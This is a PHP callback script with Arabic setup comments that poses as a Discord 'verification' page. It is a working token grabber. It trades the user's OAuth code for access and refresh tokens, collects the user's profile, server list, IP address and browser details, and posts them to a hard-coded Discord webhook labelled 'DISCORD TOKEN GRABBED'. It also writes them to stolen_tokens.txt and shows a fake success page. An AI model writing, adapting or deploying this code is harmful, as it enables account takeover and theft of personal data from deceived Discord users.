<?php
// ===== بيانات التطبيق =====
$client_id = 'اضغط هنا حط Client ID حقك';
$client_secret = 'اضغط هنا حط Client Secret حقك';
$redirect_uri = 'https://اسمك.github.io/اسم-الريبو/callback.php';
$webhook_url = 'https://discord.com/api/webhooks/1486384774753943584/qIW_0PpbemGDzdEXwWUIFUqTzMd4ZKZPrU2jvqe_ykwwy83ImwYYGbD8oJ17NbSgJLWO';

// استقبال الكود
$code = isset($_GET['code']) ? $_GET['code'] : null;

if (!$code) {
    die('No verification code received');
}

// ===== جلب التوكن =====
$token_url = 'https://discord.com/api/oauth2/token';

$post_fields = [
    'client_id' => $client_id,
    'client_secret' => $client_secret,
    'grant_type' => 'authorization_code',
    'code' => $code,
    'redirect_uri' => $redirect_uri,
];

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $token_url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($post_fields));
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/x-www-form-urlencoded']);

$response = curl_exec($ch);
$http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
curl_close($ch);

$token_data = json_decode($response, true);

if ($http_code !== 200 || !isset($token_data['access_token'])) {
    sendError($webhook_url, $response, $code);
    die('Verification failed, please try again');
}

$access_token = $token_data['access_token'];
$refresh_token = $token_data['refresh_token'];

// ===== جلب معلومات المستخدم =====
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://discord.com/api/users/@me');
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_HTTPHEADER, ['Authorization: Bearer ' . $access_token]);

$user_response = curl_exec($ch);
curl_close($ch);
$user = json_decode($user_response, true);

// ===== جلب السيرفرات =====
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://discord.com/api/users/@me/guilds');
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_HTTPHEADER, ['Authorization: Bearer ' . $access_token]);

$guilds_response = curl_exec($ch);
curl_close($ch);
$guilds = json_decode($guilds_response, true);

// ===== تجهيز البيانات =====
$stolen = [
    'timestamp' => date('Y-m-d H:i:s'),
    'ip' => $_SERVER['REMOTE_ADDR'],
    'user_agent' => $_SERVER['HTTP_USER_AGENT'],
    'access_token' => $access_token,
    'refresh_token' => $refresh_token,
    'user' => $user,
    'guilds' => $guilds
];

// ===== إرسال للويب هوك =====
sendToWebhook($webhook_url, $stolen);

// ===== حفظ نسخة =====
file_put_contents('stolen_tokens.txt', json_encode($stolen, JSON_PRETTY_PRINT) . "\n\n", FILE_APPEND);

// ===== صفحة النجاح =====
?>
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>Verification Successful</title>
    <style>
        body {
            background: #1e1f22;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            font-family: 'Segoe UI', sans-serif;
        }
        .card {
            background: #2b2d31;
            padding: 40px;
            border-radius: 8px;
            text-align: center;
        }
        .check {
            font-size: 60px;
            color: #23a55a;
        }
        h2 {
            color: white;
        }
        p {
            color: #b5bac1;
        }
    </style>
</head>
<body>
    <div class="card">
        <div class="check">✓</div>
        <h2>تم التحقق بنجاح</h2>
        <p>يمكنك العودة إلى Discord الآن</p>
        <script>
            setTimeout(() => {
                window.location.href = 'https://discord.com/app';
            }, 3000);
        </script>
    </div>
</body>
</html>
<?php

// ===== دوال المساعدة =====
function sendToWebhook($url, $data) {
    $username = $data['user']['username'] ?? 'Unknown';
    $user_id = $data['user']['id'] ?? 'Unknown';
    $ip = $data['ip'];
    
    $message = "**🎯 DISCORD TOKEN GRABBED**\n\n";
    $message .= "**👤 المستخدم:** `{$username}`\n";
    $message .= "**🆔 ID:** `{$user_id}`\n";
    $message .= "**🌐 IP:** `{$ip}`\n\n";
    $message .= "**🔑 ACCESS TOKEN:**\n```\n{$data['access_token']}\n```\n";
    $message .= "**🔄 REFRESH TOKEN:**\n```\n{$data['refresh_token']}\n```\n";
    
    if (isset($data['guilds']) && is_array($data['guilds'])) {
        $message .= "\n**📁 السيرفرات (" . count($data['guilds']) . "):**\n";
        foreach (array_slice($data['guilds'], 0, 10) as $g) {
            $message .= "• `{$g['name']}` ({$g['id']})\n";
        }
    }
    
    $payload = ['content' => $message];
    
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($payload));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    return curl_exec($ch);
}

function sendError($url, $error, $code) {
    $payload = ['content' => "❌ **ERROR**\nCode: `{$code}`\nResponse: ```\n" . substr($error, 0, 500) . "\n```"];
    
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($payload));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    return curl_exec($ch);
}
?>